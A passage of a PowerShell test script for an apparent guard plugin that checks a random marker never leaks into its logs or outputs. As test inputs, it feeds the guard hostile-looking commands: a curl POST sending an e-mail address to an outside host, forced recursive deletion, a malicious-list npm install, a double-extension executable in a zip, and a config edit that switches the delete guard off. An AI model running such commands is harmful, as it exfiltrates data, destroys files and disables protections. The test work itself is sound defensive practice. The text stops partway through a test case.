. "$PSScriptRoot\lib\testlib.ps1"
. "$PSScriptRoot\samples\hook\hookharness.ps1"
. "$PSScriptRoot\samples\file\samplelib.ps1"

# t_taint.ps1 - T-TAINT (03-features 15.2): taint marker + reverse assertions over every output channel.
#
# Each run makes a fresh marker 'PCGT' + 16 random characters and plants it in content fields:
#   hooks (guard.ps1 run the way hooks.json wires it):
#     H1 commit target file name / H1 secret file content and commit message / H2 protected e-mail slot /
#     H3 delete target path / H4 launch target path / H4 install package name / HX-04 settings path /
#     HX-03 config path (home folder whose name carries the marker)
#   engines: check-file target name and content (text file, zip with a marker entry name), check-link URL path
#     and query (plain and with a finding), check-repo folder file names and content, check-package name,
#     redact: file name, personal data in a csv, a docx and an xlsx, the name list, refused and damaged files
#   skill scripts: quarantine move / restore / delete target names (path and box item id), setup check /
#     init-config / selftest-mark and stats summary / share / feedback with environment values carrying the marker
# Then (1) the marker must not appear - case-insensitive, also as base64 (3 byte offsets, UTF-8 and UTF-16LE)
# and as percent-encoded text - in events.jsonl, quarantine ledger fields, state.json, any other file the product
# writes under the state folder, hook stdout/stderr, engine stdout/stderr, skill script stdout/stderr and stats
# output, outside the fixed exception list below; and (2) at the same time the values that must remain are there
# (event row counts, kind / hook / rule_id / verdict, engine JSON verdict), so doing nothing cannot pass.
# A place where the marker shows up that is not an exception is either a failure (new) or a listed known leak.
# Known leaks are strict expected failures: the case fails when the leak is no longer observed, so a fix is noticed.
#
# Nothing is sent, installed, opened or run: the hook only judges command text, the engines run offline
# (online_lookup false), and the only deletions are quarantine QA-03 deletions of files this run created in its
# own temp folder. Hit identifiers printed here are channel and field names only, never values.
# Pure ASCII, Windows PowerShell 5.1.

$script:Watch0 = [System.Diagnostics.Stopwatch]::StartNew()

# ---------------------------------------------------------------- marker and its encoded forms

function New-RandomText {
    param([int]$Length)
    $alphabet = 'abcdefghijklmnopqrstuvwxyz0123456789'
    $rng = New-Object System.Security.Cryptography.RNGCryptoServiceProvider
    $buf = New-Object byte[] $Length
    $rng.GetBytes($buf)
    $rng.Dispose()
    $sb = New-Object System.Text.StringBuilder
    foreach ($b in $buf) { [void]$sb.Append($alphabet[[int]$b % $alphabet.Length]) }
    return $sb.ToString()
}

function Get-B64Cores {
    # Base64 text of the bytes at the three byte offsets, cut to the part that depends on these bytes only.
    param([byte[]]$Bytes)
    $out = @()
    for ($k = 0; $k -lt 3; $k++) {
        $buf = New-Object byte[] ($k + $Bytes.Length)
        for ($i = 0; $i -lt $k; $i++) { $buf[$i] = 0x41 }
        [Array]::Copy($Bytes, 0, $buf, $k, $Bytes.Length)
        $s = [Convert]::ToBase64String($buf)
        $start = 0
        if ($k -gt 0) { $start = 4 }
        $end = 4 * [Math]::Floor($buf.Length / 3)
        if ($end -gt $start) { $out += $s.Substring($start, [int]($end - $start)) }
    }
    return $out
}

function Get-PercentForm {
    param([byte[]]$Bytes)
    return (-join ($Bytes | ForEach-Object { '%' + $_.ToString('X2') }))
}

function Get-TaintForms {
    param([string]$Marker)
    $forms = New-Object System.Collections.ArrayList
    $utf16 = New-Object System.Text.UnicodeEncoding($false, $false)
    foreach ($v in @($Marker, $Marker.ToLowerInvariant(), $Marker.ToUpperInvariant())) {
        if (-not $forms.Contains($v)) { [void]$forms.Add($v) }
        $u8 = $script:Utf8NoBom.GetBytes($v)
        $u16 = $utf16.GetBytes($v)
        foreach ($c in (@(Get-B64Cores $u8) + @(Get-B64Cores $u16))) { if (-not $forms.Contains($c)) { [void]$forms.Add($c) } }
        foreach ($p in @((Get-PercentForm $u8), (Get-PercentForm $u16))) { if (-not $forms.Contains($p)) { [void]$forms.Add($p) } }
    }
    return ,$forms
}

$script:Marker = 'PCGT' + (New-RandomText 16)
$script:MarkerLower = $script:Marker.ToLowerInvariant()
$script:Forms = Get-TaintForms $script:Marker

function Test-Tainted {
    param([string]$S)
    if ([string]::IsNullOrEmpty($S)) { return $false }
    foreach ($f in $script:Forms) {
        if ($S.IndexOf([string]$f, [StringComparison]::OrdinalIgnoreCase) -ge 0) { return $true }
    }
    return $false
}

function Get-SafeSegment {
    param([string]$Name)
    if (Test-Tainted $Name) { return '<M>' }
    return $Name
}

function Add-JsonTaintPaths {
    # Walks a ConvertFrom-Json value; adds 'a.b[].c' for every string (or property name) that holds the marker.
    param($Node, [string]$Path, [System.Collections.ArrayList]$Out)
    if ($null -eq $Node) { return }
    $label = $Path
    if ([string]::IsNullOrEmpty($label)) { $label = '(value)' }
    if ($Node -is [string]) {
        if (Test-Tainted $Node) { [void]$Out.Add($label) }
        return
    }
    if ($Node -is [System.Array]) {
        foreach ($x in $Node) { Add-JsonTaintPaths $x ($Path + '[]') $Out }
        return
    }
    if ($Node -is [System.Management.Automation.PSCustomObject]) {
        foreach ($p in $Node.PSObject.Properties) {
            $seg = Get-SafeSegment ([string]$p.Name)
            $child = $seg
            if (-not [string]::IsNullOrEmpty($Path)) { $child = $Path + '.' + $seg }
            if ($seg -eq '<M>') { [void]$Out.Add($child + '{name}') }
            Add-JsonTaintPaths $p.Value $child $Out
        }
        return
    }
    if (Test-Tainted ([string]$Node)) { [void]$Out.Add($label) }
}

function Get-TextHits {
    # Hit ids for one output text. JSON text (one object, or JSON lines with -Lines) is walked field by field;
    # anything else is one 'raw' hit. A JSON text whose raw form holds the marker where no field does also
    # gets a 'raw' hit (an escaped form the walk cannot see).
    param([string]$Channel, [string]$Text, [switch]$Lines)
    $hits = New-Object System.Collections.ArrayList
    if ([string]::IsNullOrEmpty($Text)) { return }
    $chunks = @($Text)
    if ($Lines) { $chunks = @($Text -split "`n" | ForEach-Object { $_.Trim() } | Where-Object { $_.Length -gt 0 }) }
    foreach ($chunk in $chunks) {
        $obj = $null
        $parsed = $false
        $t = $chunk.Trim()
        if ($t.StartsWith('{') -or $t.StartsWith('[')) {
            try { $obj = ConvertFrom-Json -InputObject $t; $parsed = $true } catch { $parsed = $false }
        }
        if ($parsed) {
            $paths = New-Object System.Collections.ArrayList
            Add-JsonTaintPaths $obj '' $paths
            foreach ($p in $paths) { $id = $Channel + ':' + $p; if (-not $hits.Contains($id)) { [void]$hits.Add($id) } }
            if (($paths.Count -eq 0) -and (Test-Tainted $chunk)) { $id = $Channel + ':raw'; if (-not $hits.Contains($id)) { [void]$hits.Add($id) } }
        } elseif (Test-Tainted $chunk) {
            $id = $Channel + ':raw'
            if (-not $hits.Contains($id)) { [void]$hits.Add($id) }
        }
    }
    return $hits
}

function Get-HomeHits {
    # Every file the product wrote under a state folder. config.json is skipped (written by this test, or by
    # setup init-config on the student's request: it holds protected_emails by design, 12.3); quarantined payload
    # files are skipped (they are the student's own file, moved). The ledger is checked field by field with the
    # ledger exceptions; file names that carry the marker are hits unless they are quarantined payloads.
    param([string]$HomeDir, [string]$Prefix)
    $hits = New-Object System.Collections.ArrayList
    if (-not [System.IO.Directory]::Exists($HomeDir)) { return }
    foreach ($f in (Get-ChildItem -LiteralPath $HomeDir -Recurse -File -Force)) {
        $rel = $f.FullName.Substring($HomeDir.Length).TrimStart([char]92)
        $relSafe = (@($rel -split '\\') | ForEach-Object { Get-SafeSegment $_ }) -join '\'
        $relLow = $rel.ToLowerInvariant()
        if ($relLow -eq 'config.json') { continue }
        if ($relLow.StartsWith('quarantine\') -and $relLow.EndsWith('.quarantined')) { continue }
        if (Test-Tainted $rel) { [void]$hits.Add($Prefix + ':filename:' + $relSafe) }
        $text = Read-Utf8Text $f.FullName
        $chan = $Prefix + ':file:' + $relSafe
        if ($relLow -eq 'logs\events.jsonl') { $chan = $Prefix + ':events' }
        elseif ($relLow -eq 'state.json') { $chan = $Prefix + ':state' }
        elseif ($relLow -eq 'quarantine\ledger.jsonl') { $chan = 'ledger' }
        $isLines = $relLow.EndsWith('.jsonl')
        foreach ($h in (Get-TextHits $chan $text -Lines:$isLines)) { if (-not $hits.Contains($h)) { [void]$hits.Add($h) } }
    }
    return $hits
}

# ---------------------------------------------------------------- exception list and known leaks (fixed)

# Places where the marker may stay (03-features 15.2 T-TAINT, "what the spec says these fields hold").
# Patterns: '*' matches within one ':'-separated part, everything else is literal.
$script:Exceptions = @(
    @{ Id = 'ledger:original_path'; Why = '12.4 quarantine ledger original_path - exists on the student PC only' },
    @{ Id = 'ledger:quarantine_path'; Why = '12.4 quarantine ledger quarantine_path - exists on the student PC only' },
    @{ Id = 'engine:*:stdout:target'; Why = 'engine JSON target - the result the student sees, not a shared record' },
    @{ Id = 'engine:*:stdout:findings[].location'; Why = 'engine JSON findings[].location - the result the student sees, not a shared record' },
    @{ Id = 'hook:H4-install:stdout:hookSpecificOutput.permissionDecisionReason#name'; Why = 'H4-03 per-name verdict: only "<name>: " occurrences in the decision text, removed before the scan' },
    # T-TAINT revision (first run, 15 observations classified): shared records stay at zero, results the student sees may name the target.
    @{ Id = 'hook:H1-name:stdout:hookSpecificOutput.permissionDecisionReason'; Why = 'H1-01 decision text names the staged file so the student knows what was stopped (student-facing)' },
    @{ Id = 'engine:check-file:stdout:target_name'; Why = '12.1 target_name - the file name of the result the student sees' },
    @{ Id = 'engine:check-file:stdout:findings[].evidence'; Why = 'finding evidence quotes the archive entry name - part of the result the student sees' },
    @{ Id = 'engine:check-link:stdout:input_defanged'; Why = '12.2 input_defanged - the defanged link of the result the student sees' },
    @{ Id = 'skill:quarantine-*:stdout:entry.original_path'; Why = 'quarantine script shows the ledger row it wrote (12.4 field, student PC only)' },
    @{ Id = 'skill:quarantine-*:stdout:entry.quarantine_path'; Why = 'quarantine script shows the ledger row it wrote (12.4 field, student PC only)' },
    @{ Id = 'skill:quarantine-list:stdout:entries[].original_path'; Why = 'quarantine list shows the ledger rows (12.4 field, student PC only)' },
    @{ Id = 'skill:quarantine-list:stdout:entries[].quarantine_path'; Why = 'quarantine list shows the ledger rows (12.4 field, student PC only)' },
    @{ Id = 'engine:check-repo:stdout:findings[].evidence'; Why = 'finding evidence quotes the auto-run script line - part of the result the student sees' },
    @{ Id = 'engine:check-repo:stdout:auto_run[].summary'; Why = '12.8 auto_run summary - part of the result the student sees' },
    @{ Id = 'engine:check-repo:stdout:auto_run[].file'; Why = '12.8 auto_run file - the same data as findings[].location' },
    @{ Id = 'engine:redact:stdout:output_name'; Why = '5.7 PW-10 output_name - the copy is named after the original; the user needs it to find the copy' },
    @{ Id = 'engine:redact:stdout:output_path'; Why = '5.7 PW-10 output_path - where the copy is' }
)

# Known leaks (strict expected failures). Filled from observation; each one is reported, never fixed here.
# Empty after the first-run classification: every observed place was a student-facing result field (see the exceptions above).
$script:KnownLeaks = @()

function ConvertTo-HitRegex {
    param([string]$Pattern)
    $parts = $Pattern -split '\*', -1
    return ('\A' + (($parts | ForEach-Object { [regex]::Escape($_) }) -join '[^:]*') + '\z')
}

function Test-Excepted {
    param([string]$Id)
    foreach ($e in $script:Exceptions) { if ([regex]::IsMatch($Id, (ConvertTo-HitRegex $e.Id))) { return $true } }
    return $false
}

function Test-KnownLeak {
    param([string]$Id)
    foreach ($k in $script:KnownLeaks) { if ($k.Id -ceq $Id) { return $true } }
    return $false
}

$script:Observed = New-Object System.Collections.ArrayList

function Assert-NoTaint {
    # Records every hit, then fails on any hit that is neither an exception nor a listed known leak.
    param([string[]]$Hits, [string]$What)
    $bad = @()
    foreach ($h in @($Hits)) {
        if ([string]::IsNullOrEmpty($h)) { continue }
        if (-not $script:Observed.Contains($h)) { [void]$script:Observed.Add($h) }
        if (Test-Excepted $h) { continue }
        if (Test-KnownLeak $h) { continue }
        $bad += $h
    }
    Assert-True ($bad.Count -eq 0) ($What + ': marker found outside the exception list at ' + ($bad -join ', '))
}

# ---------------------------------------------------------------- child process helper (engines, skill scripts)

function Invoke-Ps {
    # Runs a .ps1 with -File in a child powershell.exe. Returns @{ Code; Stdout; Stderr }.
    param([string]$Script, [string[]]$ArgList, [string]$HomeDir, [hashtable]$Env = @{}, [string]$Cwd = '', [int]$TimeoutSec = 120)
    $all = @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', $Script) + @($ArgList)
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $script:PsExe
    $psi.Arguments = (($all | ForEach-Object { Quote-WinArg $_ }) -join ' ')
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardInput = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    if ($Cwd) { $psi.WorkingDirectory = $Cwd }
    $psi.EnvironmentVariables['PSModulePath'] = [Environment]::GetEnvironmentVariable('PSModulePath', 'Machine')
    $psi.EnvironmentVariables['PCGUARD_HOME'] = $HomeDir
    if ($psi.EnvironmentVariables.ContainsKey('PCGUARD_TEST_FAULT')) { $psi.EnvironmentVariables.Remove('PCGUARD_TEST_FAULT') }
    foreach ($k in $Env.Keys) { $psi.EnvironmentVariables[[string]$k] = [string]$Env[$k] }
    $p = [System.Diagnostics.Process]::Start($psi)
    $p.StandardInput.Close()
    $msOut = New-Object System.IO.MemoryStream
    $msErr = New-Object System.IO.MemoryStream
    $t1 = $p.StandardOutput.BaseStream.CopyToAsync($msOut)
    $t2 = $p.StandardError.BaseStream.CopyToAsync($msErr)
    if (-not $p.WaitForExit($TimeoutSec * 1000)) {
        try { $p.Kill() } catch { }
        throw ('child script did not finish within ' + $TimeoutSec + ' seconds')
    }
    [void]$t1.Wait(10000)
    [void]$t2.Wait(10000)
    return @{ Code = $p.ExitCode; Stdout = $script:Utf8NoBom.GetString($msOut.ToArray()); Stderr = $script:Utf8NoBom.GetString($msErr.ToArray()) }
}

function ConvertFrom-OneJson {
    param([string]$Text, [string]$What)
    $t = $Text.Trim()
    Assert-True ($t.StartsWith('{') -and $t.EndsWith('}')) ($What + ': stdout is not one JSON object')
    $o = $null
    try { $o = ConvertFrom-Json -InputObject $t } catch { throw ($What + ': stdout is not parseable JSON') }
    return $o
}

# ---------------------------------------------------------------- folders

$M = $script:Marker
$Ml = $script:MarkerLower
$script:FakeTemp = New-TestFolder 'ftemp'
$script:FakeProfile = New-TestFolder 'profile'
$script:WatchDir = New-TestFolder 'watch'
$script:OutDir = New-TestFolder 'outside'
$script:Work = New-TestFolder 'work'
$script:DblExe = '.e' + 'xe'

function New-CfgHome {
    param([string]$Extra = '')
    $h = New-TestHome
    $w = ConvertTo-Json -InputObject ([string]$script:WatchDir) -Compress
    Write-TestFile (Join-Path $h 'config.json') ('{"schema_version":"1","watch_dirs":[' + $w + ']' + $Extra + '}')
    return $h
}

function Invoke-Hook {
    param([string]$Command, [string]$Cwd, [string]$Tool = 'Bash', [string]$HomeDir = '', [hashtable]$Env = $null)
    if ([string]::IsNullOrEmpty($HomeDir)) { $HomeDir = New-CfgHome }
    if ($null -eq $Env) { $Env = @{ TEMP = $script:FakeTemp; TMP = $script:FakeTemp; USERPROFILE = $script:FakeProfile } }
    $json = New-HookJson -Command $Command -Cwd $Cwd -Tool $Tool
    $r = Invoke-Guard -InputText $json -HomeDir $HomeDir -Env $Env
    $r['Home'] = $HomeDir
    return $r
}

function Get-HookRows {
    param([string]$HomeDir)
    return ,@(Read-Events $HomeDir | Where-Object { $_.kind -like 'hook_*' })
}

function Assert-HookOutcome {
    # Reverse assertions: decision, exactly one hook row with the expected kind / hook / rule id.
    param($R, [string]$Decision, [string]$Hook, [string]$RuleLike, [string]$What)
    Assert-True (-not $R.TimedOut) ($What + ': guard timed out')
    Assert-Equal 0 $R.Code ($What + ': exit code')
    Assert-Equal $Decision (Get-Decision $R) ($What + ': decision')
    $kind = 'hook_ask'
    if ($Decision -eq 'deny') { $kind = 'hook_block' }
    $rows = Get-HookRows $R.Home
    Assert-Equal 1 $rows.Count ($What + ': hook event rows')
    Assert-Equal $kind ([string]$rows[0].kind) ($What + ': event kind')
    Assert-Equal $Hook ([string]$rows[0].hook) ($What + ': event hook')
    Assert-True ([string]$rows[0].rule_id -like $RuleLike) ($What + ': event rule_id is ' + [string]$rows[0].rule_id + ', expected ' + $RuleLike)
    Assert-True ((Get-Reason $R).Contains('/plugin disable pcguard-oss')) ($What + ': decision text has the escape hatch')
    return $rows
}

function Get-HookHits {
    # Hook stdout / stderr plus everything under the hook's state folder.
    param($R, [string]$CaseId, [string]$StdoutOverride = $null)
    $out = $R.Stdout
    if ($PSBoundParameters.ContainsKey('StdoutOverride')) { $out = $StdoutOverride }
    $hits = @()
    $hits += @(Get-TextHits ('hook:' + $CaseId + ':stdout') $out)
    $hits += @(Get-TextHits ('hook:' + $CaseId + ':stderr') $R.Stderr)
    $hits += @(Get-HomeHits $R.Home ('hook:' + $CaseId))
    return $hits
}

# ---------------------------------------------------------------- detector self check

Invoke-Case 'T-TAINT detector: finds the marker plain, in other case, as base64 (3 offsets, UTF-8 / UTF-16LE) and percent-encoded; ignores a different marker' {
    Assert-True ($M -cmatch '\APCGT[a-z0-9]{16}\z') 'marker shape is PCGT + 16 random characters'
    Assert-True (Test-Tainted ('x ' + $M + ' y')) 'plain'
    Assert-True (Test-Tainted ('x' + $M.ToUpperInvariant())) 'upper case'
    Assert-True (Test-Tainted ('x' + $Ml)) 'lower case'
    $utf16 = New-Object System.Text.UnicodeEncoding($false, $false)
    foreach ($pre in @('', 'a', 'ab')) {
        $b8 = [Convert]::ToBase64String($script:Utf8NoBom.GetBytes($pre + $M + 'tail'))
        Assert-True (Test-Tainted ('k=' + $b8)) ('base64 UTF-8 offset ' + $pre.Length)
        $b16 = [Convert]::ToBase64String($utf16.GetBytes($pre + $M + 'tail'))
        Assert-True (Test-Tainted ('k=' + $b16)) ('base64 UTF-16LE offset ' + $pre.Length)
    }
    Assert-True (Test-Tainted ('q=' + (Get-PercentForm ($script:Utf8NoBom.GetBytes($M))).ToLowerInvariant())) 'percent-encoded'
    Assert-True (-not (Test-Tainted ('x PCGT' + (New-RandomText 16) + ' y'))) 'a different marker is not a hit'
    $j = '{"a":{"b":["ok","' + $M + '"]},"c":"' + [Convert]::ToBase64String($script:Utf8NoBom.GetBytes($M)) + '"}'
    $h = @(Get-TextHits 'probe' $j)
    Assert-Equal 'probe:a.b[],probe:c' ((@($h) | Sort-Object) -join ',') 'JSON walk reports field paths'
    $u = '{"a":"P' + $M.Substring(1) + '"}'
    Assert-Equal 'probe:a' ((@(Get-TextHits 'probe' $u)) -join ',') 'escaped JSON text is decoded before the search'
    Assert-True (Test-Excepted 'engine:check-repo:stdout:findings[].location') 'exception pattern matches'
    Assert-True (-not (Test-Excepted 'engine:check-repo:stdout:findings[].title')) 'exception pattern is literal outside *'
    Assert-True (-not (Test-Excepted 'engine:check-repo:events')) 'a shared record is never an exception'
    Assert-True (-not (Test-Excepted 'skill:quarantine-move:events')) 'the quarantine wildcard covers stdout entry fields only'
}

# ================================================================ hooks

Invoke-Case 'T-TAINT H1 commit target file name (H1-01): deny, one hook_block H1 row, marker only where listed' {
    $repo = New-TestRepo 'r-taint-name' @{ ($M + '.pem') = 'x'; 'README.md' = 'hello' } -Stage
    $r = Invoke-Hook 'git commit -m "add files"' $repo 'Bash' (New-TestHome)
    [void](Assert-HookOutcome $r 'deny' 'H1' 'H1-01' 'H1 name')
    Assert-NoTaint (Get-HookHits $r 'H1-name') 'H1 name'
}

Invoke-Case 'T-TAINT H1 secret file content + commit message (H1-02): deny, one hook_block H1 row, marker nowhere' {
    $secret = New-FakeSecret 'github_token'
    $repo = New-TestRepo 'r-taint-content' @{ 'notes.txt' = ('owner ' + $M + "`n" + 'token = ' + $secret + "`n") } -Stage
    $r = Invoke-Hook ('git commit -m "' + $M + ' notes"') $repo 'Bash' (New-TestHome)
    $rows = Assert-HookOutcome $r 'deny' 'H1' 'H1-02' 'H1 content'
    Assert-Equal 1 ([int]$rows[0].count) 'H1 content: count = number of secret matches'
    Assert-True (-not $r.Stdout.Contains('A1b2A1b2')) 'H1 content: secret value is not printed'
    Assert-NoTaint (Get-HookHits $r 'H1-content') 'H1 content'
}

function Test-HasModule {
    # True when the $script:Modules table of a guard.ps1 text has a row for the hook.
    param([string]$Text, [string]$Hook)
    $block = [regex]::Match($Text, '(?ms)^\$script:Modules\s*=\s*@\((.*?)^\)')
    if (-not $block.Success) { return $false }
    return [regex]::IsMatch($block.Groups[1].Value, ("Hook\s*=\s*'" + $Hook + "'"))
}

Invoke-Case 'T-TAINT H2 self-detection: the module table parser finds an H2 row only when there is one' {
    $nl = "`n"
    $with = '$script:Modules = @(' + $nl + "    @{ Hook = 'H1'; Tools = @('Bash'); Func = 'Invoke-ModuleH1' }," + $nl + "    @{ Hook = 'H2'; Tools = @('Bash'); Func = 'Invoke-ModuleH2' }" + $nl + ')' + $nl
    $without = '$script:Modules = @(' + $nl + "    @{ Hook = 'H1'; Tools = @('Bash'); Func = 'Invoke-ModuleH1' }" + $nl + ')' + $nl + "# Hook = 'H2' later" + $nl
    Assert-True (Test-HasModule $with 'H2') 'a table with an H2 row'
    Assert-True (-not (Test-HasModule $without 'H2')) 'a table without an H2 row (mention outside the table)'
    Assert-True (Test-HasModule (Read-Utf8Text (Join-Path $script:RepoRoot 'hooks\guard.ps1')) 'H1') 'the real guard.ps1 table is found (H1 row)'
}

$script:HasH2 = Test-HasModule (Read-Utf8Text (Join-Path $script:RepoRoot 'hooks\guard.ps1')) 'H2'
if ($script:HasH2) {
    Invoke-Case 'T-TAINT H2 protected e-mail slot (curl to an outside host): deny, one hook_block H2 row with rule H2-0*, marker nowhere' {
        $email = 'student.' + $Ml + [char]64 + 'example.com'
        $h = New-TestHome
        Write-TestFile (Join-Path $h 'config.json') ('{"schema_version":"1","watch_dirs":[],"protected_emails":[' + (ConvertTo-Json -InputObject $email -Compress) + ']}')
        $r = Invoke-Hook ('curl -s -X POST -d "contact=' + $email + '" https://outside.example.com/collect') $script:Work 'Bash' $h
        [void](Assert-HookOutcome $r 'deny' 'H2' 'H2-0*' 'H2 email')
        Assert-NoTaint (Get-HookHits $r 'H2-email') 'H2 email'
    }
} else {
    Write-Host 'SKIP T-TAINT H2 protected e-mail slot (SKIP-pending: hooks\guard.ps1 has no H2 row in $script:Modules yet; rerun after H2 lands)'
}

Invoke-Case 'T-TAINT H3 delete target path outside the watch folders (H3-01): deny, one hook_block H3 row, marker nowhere' {
    $target = Join-Path $script:OutDir ($M + '-keep')
    Write-TestFile (Join-Path $target 'a.txt') 'a'
    $r = Invoke-Hook ('Remove-Item -Recurse -Force "' + $target + '"') $script:OutDir 'PowerShell'
    [void](Assert-HookOutcome $r 'deny' 'H3' 'H3-01' 'H3 delete')
    Assert-NoTaint (Get-HookHits $r 'H3-delete') 'H3 delete'
}

Invoke-Case 'T-TAINT H4 launch target path inside a watch folder (H4-01): deny, one hook_block H4 row, marker nowhere' {
    $prog = Join-Path $script:WatchDir ($M + '-setup' + $script:DblExe)
    Write-TestFile $prog 'test'
    $r = Invoke-Hook ('Start-Process "' + $prog + '"') $script:Work 'PowerShell'
    [void](Assert-HookOutcome $r 'deny' 'H4' 'H4-01' 'H4 launch')
    Assert-NoTaint (Get-HookHits $r 'H4-launch') 'H4 launch'
}

# A malicious-list name (read from rules\lists at run time, as t_hook_inst.ps1 does) next to the marker name,
# so the command is denied and the decision text lists both names with their verdicts (H4-03).
function Get-MalPick {
    param([string]$Eco)
    $items = @(((Read-Utf8Text (Join-Path $script:RepoRoot 'rules\lists\packages-malicious.json')) | ConvertFrom-Json).items)
    $versioned = $null
    foreach ($it in $items) {
        if ($it.ecosystem -ne $Eco) { continue }
        foreach ($e in @($it.entries)) {
            $n = [string]$e.name
            if ($n.StartsWith('@') -or ($n.Length -lt 5) -or ($n -notmatch '^[A-Za-z0-9._~-]+$')) { continue }
            if ($null -eq $e.versions) { return @{ Name = $n; Version = '' } }
            if (($null -eq $versioned) -and (@($e.versions).Count -gt 0) -and ([string]@($e.versions)[0] -match '^[0-9]+(\.[0-9]+){0,3}$')) {
                $versioned = @{ Name = $n; Version = [string]@($e.versions)[0] }
            }
        }
    }
    if ($null -eq $versioned) { throw ('no usable malicious-list entry for ' + $Eco) }
    return $versioned
}

Invoke-Case 'T-TAINT H4 install package name (H4-03): deny, one hook_block H4 row (count 2), marker only as "<name>: " in the decision text' {
    $mal = Get-MalPick 'npm'
    $malSpec = $mal.Name
    if ($mal.Version) { $malSpec = $mal.Name + '@' + $mal.Version }
    $r = Invoke-Hook ('npm install ' + $malSpec + ' ' + $Ml) $script:Work 'Bash' (New-TestHome)
    $rows = Assert-HookOutcome $r 'deny' 'H4' 'H4-03' 'H4 install'
    Assert-Equal 2 ([int]$rows[0].count) 'H4 install: count = number of names'
    Assert-True (@($rows[0].rule_ids) -contains 'H4-03') 'H4 install: rule_ids has H4-03'
    # Exception H4-03: the name followed by ': ' inside permissionDecisionReason only. It must be there (the
    # exception is used, not assumed), then it is removed and the rest of stdout is scanned like any other.
    $reason = Get-Reason $r
    $nameTag = $Ml + ': '
    Assert-True ($reason.IndexOf($nameTag, [StringComparison]::Ordinal) -ge 0) 'H4 install: decision text lists the name with its verdict'
    $o = ConvertFrom-Json -InputObject $r.Stdout
    $o.hookSpecificOutput.permissionDecisionReason = $reason.Replace($nameTag, '<name>: ')
    $stripped = ConvertTo-Json -InputObject $o -Depth 10 -Compress
    $hits = @(Get-HookHits $r 'H4-install' $stripped)
    $hits += 'hook:H4-install:stdout:hookSpecificOutput.permissionDecisionReason#name'
    Assert-NoTaint $hits 'H4 install'
}

Invoke-Case 'T-TAINT HX-04 Claude Code settings path in a marker folder: ask, one hook_ask HX row (HX-04), marker nowhere' {
    $proj = Join-Path $script:Work ($M + '-proj')
    Write-TestFile (Join-Path $proj '.claude\settings.json') '{}'
    $r = Invoke-Hook ('Set-Content -Path "' + (Join-Path $proj '.claude\settings.json') + '" -Value ''{}''') $script:Work 'PowerShell'
    [void](Assert-HookOutcome $r 'ask' 'HX' 'HX-04' 'HX settings')
    Assert-NoTaint (Get-HookHits $r 'HX-settings') 'HX settings'
}

Invoke-Case 'T-TAINT HX-03 config.json under a home folder whose path carries the marker: ask, one hook_ask HX row (HX-03), marker nowhere' {
    $prof = New-TestFolder ($M + '-prof')
    $h = Join-Path $prof '.pcguard'
    Write-TestFile (Join-Path $h 'config.json') '{"schema_version":"1","watch_dirs":[]}'
    $envs = @{ TEMP = $script:FakeTemp; TMP = $script:FakeTemp; USERPROFILE = $prof }
    $r = Invoke-Hook 'echo ''{"delete_guard":"off"}'' > ~/.pcguard/config.json' $script:Work 'Bash' $h $envs
    [void](Assert-HookOutcome $r 'ask' 'HX' 'HX-03' 'HX config')
    Assert-NoTaint (Get-HookHits $r 'HX-config') 'HX config'
}

# ================================================================ engines, quarantine, stats (one state folder)
# The state folder of these runs is itself named with the marker (an environment value: PCGUARD_HOME).

$script:EngHome = New-TestFolder ($M + '-home')
$script:Samples = New-TestFolder ($M + '-samples')
$script:Kinds = New-Object System.Collections.ArrayList

function Invoke-Engine {
    param([string]$Name, [string[]]$ArgList)
    return (Invoke-Ps (Join-Path $script:RepoRoot ('engine\' + $Name + '.ps1')) $ArgList $script:EngHome @{} $script:Work)
}

function Get-EngRows { return ,@(Read-Events $script:EngHome) }

function Assert-EngineRun {
    # Reverse assertions for one engine call: exit 0, JSON verdict, exactly one new event row of the kind with
    # the same verdict and count 1. Returns the JSON.
    param($R, [string]$Tool, [string]$Kind, [string]$What)
    Assert-Equal 0 $R.Code ($What + ': exit code')
    $o = ConvertFrom-OneJson $R.Stdout $What
    Assert-Equal $Tool ([string]$o.tool) ($What + ': tool')
    Assert-True (@('safe', 'caution', 'danger', 'unknown') -ccontains [string]$o.verdict) ($What + ': JSON has a verdict')
    [void]$script:Kinds.Add($Kind)
    $rows = Get-EngRows
    Assert-Equal $script:Kinds.Count $rows.Count ($What + ': event rows so far')
    $last = $rows[$rows.Count - 1]
    Assert-Equal $Kind ([string]$last.kind) ($What + ': event kind')
    Assert-Equal ([string]$o.verdict) ([string]$last.verdict) ($What + ': event verdict = JSON verdict')
    # 13.1: count = number of targets (1); 12.8: check_repo count = number of files scanned.
    $expCount = 1
    if ($Kind -eq 'check_repo') { $expCount = [int]$o.files_scanned }
    Assert-Equal $expCount ([int]$last.count) ($What + ': event count')
    return $o
}

function Get-EngineHits {
    param($R, [string]$Tool)
    $hits = @()
    $hits += @(Get-TextHits ('engine:' + $Tool + ':stdout') $R.Stdout)
    $hits += @(Get-TextHits ('engine:' + $Tool + ':stderr') $R.Stderr)
    return $hits
}

Invoke-Case 'T-TAINT check-file text file (marker in name and content): verdict safe, check_file row' {
    $p = Join-Path $script:Samples ($M + '-notes.txt')
    Write-TestFile $p ('plain notes ' + $M + "`r`n" + 'line two ' + $Ml + "`r`n")
    $r = Invoke-Engine 'check-file' @('-Path', $p, '-Json')
    $o = Assert-EngineRun $r 'check-file' 'check_file' 'check-file text'
    Assert-Equal 'safe' ([string]$o.verdict) 'check-file text: verdict'
    Assert-Equal '.txt' ([string]$o.target_ext) 'check-file text: target_ext'
    Assert-NoTaint (Get-EngineHits $r 'check-file') 'check-file text'
}

Invoke-Case 'T-TAINT check-file zip (marker in zip name, entry name and entry content): verdict danger (F-ARC-02), check_file row' {
    $data = $script:Utf8NoBom.GetBytes('content ' + $M)
    $zip = Join-Path $script:Samples ($M + '-bundle.zip')
    [void](Write-PcgTestBytes -Path $zip -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = ($M + '-invoice.pdf' + $script:DblExe); Data = $data }, @{ Name = ($M + '.txt'); Data = $data })))
    $r = Invoke-Engine 'check-file' @('-Path', $zip, '-Json')
    $o = Assert-EngineRun $r 'check-file' 'check_file' 'check-file zip'
    Assert-Equal 'danger' ([string]$o.verdict) 'check-file zip: verdict'
    Assert-True (@($o.findings | ForEach-Object { [string]$_.rule_id }) -contains 'F-ARC-02') 'check-file zip: F-ARC-02 finding'
